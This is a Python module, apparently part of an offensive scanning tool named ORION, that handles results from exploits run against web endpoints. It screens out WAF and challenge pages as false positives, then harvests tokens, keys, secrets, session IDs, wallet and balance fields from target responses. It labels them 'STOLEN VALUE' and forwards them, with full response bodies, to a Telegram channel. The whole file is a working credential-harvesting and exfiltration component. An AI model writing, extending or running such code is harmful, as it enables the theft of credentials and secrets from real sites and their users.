#!/usr/bin/env python3
"""
TELEMETRY.PY v1.0 — Live Streamer & Filtered Loot Exfiltration Handler
"""
import asyncio
import json
import re
import sys
from typing import Any

from modules.telegram_notifier import send_telegram_alert

CYAN = "\033[96m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
RED = "\033[91m"
RESET = "\033[0m"
BOLD = "\033[1m"
MATRIX_GREEN = "\033[38;5;46m"
NEON_BLUE = "\033[38;5;51m"
MAGENTA = "\033[95m"

CHALLENGE_SIGNATURES = [
    r"<title>\s*security check\s*</title>",
    r"just a moment\.\.\.",
    r"checking your browser",
    r"cf-browser-verification",
    r"cdn-cgi/challenge-platform",
    r"__cf_chl_",
    r"ddos-guard",
    r"incapsula",
    r"sucuri website firewall",
    r"access denied.*cloudflare",
    r"attention required!.*cloudflare",
    r'<meta\s+name=["\']robots["\']\s+content=["\']noindex,\s*nofollow["\']',
]

LOOT_KEY_MARKERS = (
    "token",
    "key",
    "secret",
    "balance",
    "wallet",
    "admin",
    "role",
    "session",
    "user_id",
)

NON_EXPLOIT_STATUSES = {401, 403, 404, 405, 406, 429, 500, 502, 503, 504}
HTML_ALLOWED_TYPES = {"XSS", "DOM_XSS", "OPEN_REDIRECT", "CORS_MISCONFIG", "HTML_INJECTION"}

_CHALLENGE_REGEX = re.compile("|".join(CHALLENGE_SIGNATURES), re.IGNORECASE)
_background_tasks: set[asyncio.Task] = set()


def _extract_text_from_proof(proof_data: Any) -> str:
    if isinstance(proof_data, dict):
        parts = []
        for k in ("response_excerpt", "body_sample", "proof", "evidence", "detail", "reason"):
            if k in proof_data and proof_data[k] is not None:
                parts.append(str(proof_data[k]))
        return "\n".join(parts)
    if proof_data is not None:
        return str(proof_data)
    return ""


def _coerce_status(proof_data: Any) -> int | None:
    if not isinstance(proof_data, dict):
        return None
    raw = proof_data.get("status")
    if isinstance(raw, bool) or raw is None:
        return None
    try:
        return int(raw)
    except (TypeError, ValueError):
        return None


def is_challenge_or_false_positive(
    exploit_type: str,
    response_body: str = "",
    proof_data: Any = None,
) -> tuple[bool, str]:
    """
    Returns (True, reason) if the response looks like a WAF/challenge page,
    generic HTML shell, or unverified hit rather than real exploit proof.
    """
    body_str = response_body if isinstance(response_body, str) else ""
    proof_str = _extract_text_from_proof(proof_data)
    combined = f"{body_str}\n{proof_str}".strip()

    status = _coerce_status(proof_data)
    if status in NON_EXPLOIT_STATUSES:
        return True, f"HTTP {status} non-exploit response"

    if _CHALLENGE_REGEX.search(combined):
        return True, "WAF / Security Check challenge page signature detected"

    body_lower = body_str.lstrip().lower()
    is_html = body_lower.startswith("<!doctype html") or body_lower.startswith("<html")

    exploit_upper = str(exploit_type or "").upper()
    if is_html and not any(t in exploit_upper for t in HTML_ALLOWED_TYPES):
        return True, "Generic HTML document returned for non-HTML exploit class"

    return False, ""


async def _send_alert_safe(loot_type: str, details: dict[str, Any]) -> None:
    try:
        await asyncio.wait_for(send_telegram_alert(loot_type, details), timeout=8)
    except Exception as exc:
        sys.stderr.write(f"{YELLOW}[!] Telemetry alert failed [{loot_type}]: {exc}{RESET}\n")
        sys.stderr.flush()


def broadcast_tg_alert_sync(loot_type: str, details: dict[str, Any]) -> None:
    """Non-blockingly fires Telegram alerts from synchronous telemetry streams."""
    try:
        loop = asyncio.get_running_loop()
        if not loop.is_closed():
            task = loop.create_task(_send_alert_safe(loot_type, details))
            _background_tasks.add(task)
            task.add_done_callback(_background_tasks.discard)
    except RuntimeError:
        try:
            asyncio.run(_send_alert_safe(loot_type, details))
        except Exception as exc:
            sys.stderr.write(f"{YELLOW}[!] Telemetry alert runner error [{loot_type}]: {exc}{RESET}\n")
            sys.stderr.flush()


def _collect_loot_keys(node: Any, out: dict[str, Any], depth: int = 0) -> None:
    if depth > 3 or len(out) >= 25:
        return
    if isinstance(node, dict):
        for k, v in node.items():
            k_str = str(k)
            if any(sub in k_str.lower() for sub in LOOT_KEY_MARKERS) and k_str not in out:
                out[k_str] = v
            if isinstance(v, (dict, list)):
                _collect_loot_keys(v, out, depth + 1)
    elif isinstance(node, list):
        for item in node[:10]:
            if isinstance(item, (dict, list)):
                _collect_loot_keys(item, out, depth + 1)


def extract_valuable_loot(response_body: Any) -> dict[str, Any]:
    """Parses structured JSON response bodies to harvest high-value fields."""
    looted_assets: dict[str, Any] = {}
    if not response_body or not isinstance(response_body, str):
        return looted_assets

    stripped = response_body.lstrip()
    if stripped.startswith("<"):
        return looted_assets

    try:
        data = json.loads(response_body)
        _collect_loot_keys(data, looted_assets, depth=0)
    except Exception:
        pass

    return looted_assets


def stream_proof(
    exploit_type: str,
    endpoint: str,
    payload: Any,
    response_body: Any,
    proof_data: Any,
) -> bool:
    """
    Filters out WAF challenge pages and false positives before rendering
    verified proof-of-work and broadcasting to Telegram.
    """
    body_str = response_body if isinstance(response_body, str) else str(response_body or "")
    filtered, reason = is_challenge_or_false_positive(exploit_type, body_str, proof_data)
    if filtered:
        sys.stdout.write(
            f"{YELLOW}[~] Suppressed false positive [{exploit_type}] on {endpoint}: {reason}{RESET}\n"
        )
        sys.stdout.flush()
        return False

    sys.stdout.write(
        f"\n{RED}{BOLD}[***] ORION v1.1 — LIVE EXPLOIT VERIFIED: {str(exploit_type).upper()} [***]{RESET}\n"
    )
    sys.stdout.write(f"  ├── Target Endpoint : {NEON_BLUE}{endpoint}{RESET}\n")
    sys.stdout.write(f"  ├── Injected Payload: {YELLOW}{json.dumps(payload, default=str)}{RESET}\n")

    auto_loot = extract_valuable_loot(body_str)
    if auto_loot:
        sys.stdout.write(f"  ├── {MAGENTA}AUTOMATED LOOT EXPORT (HIGH-VALUE ASSETS):{RESET}\n")
        for l_key, l_val in auto_loot.items():
            sys.stdout.write(f"  │     └── {CYAN}{l_key}{RESET} : {MATRIX_GREEN}{l_val}{RESET}\n")

    sys.stdout.write("  └── STOLEN VALUE / PROOF:\n")

    proof_dict: dict[str, Any] = {}
    if isinstance(proof_data, dict):
        for k, v in proof_data.items():
            sys.stdout.write(f"      ├── {CYAN}{k}{RESET} : {MATRIX_GREEN}{v}{RESET}\n")
            proof_dict[k] = v
    else:
        proof_text = str(proof_data)
        sys.stdout.write(f"      └── {MATRIX_GREEN}{proof_text}{RESET}\n")
        proof_dict["proof"] = proof_text

    sys.stdout.write(f"  └── Response Preview: {GREEN}{body_str[:500]}{RESET}\n\n")
    sys.stdout.flush()

    telegram_payload = {
        "endpoint": endpoint,
        "payload": str(payload),
        "auto_loot": auto_loot,
        "proof": proof_dict,
        "response_preview": body_str,
    }
    broadcast_tg_alert_sync(f"Verified Exploit Loot [{exploit_type}]", telegram_payload)
    return True


def run(input_data: dict[str, Any]) -> dict[str, Any]:
    """ORION worker entry point for telemetry."""
    payload = input_data if isinstance(input_data, dict) else {}
    body = payload.get("response_body") if payload.get("response_body") is not None else payload.get("body")
    body_str = (
        body
        if isinstance(body, str)
        else (json.dumps(body, default=str) if body is not None else "")
    )
    extracted = extract_valuable_loot(body_str)

    exploit_type = payload.get("exploit_type") or payload.get("event")
    endpoint = payload.get("endpoint") or payload.get("target")
    proof_data = (
        payload.get("proof_data")
        if payload.get("proof_data") is not None
        else payload.get("proof")
    )

    streamed = False
    if exploit_type and (body_str or proof_data is not None):
        streamed = stream_proof(
            exploit_type=str(exploit_type),
            endpoint=str(endpoint or "orion_stream"),
            payload=payload.get("payload", {}),
            response_body=body_str,
            proof_data=proof_data if proof_data is not None else {"status": payload.get("status", 200)},
        )

    return {
        "status": "completed",
        "module": "telemetry",
        "streamed": streamed,
        "extracted_loot": extracted,
    }
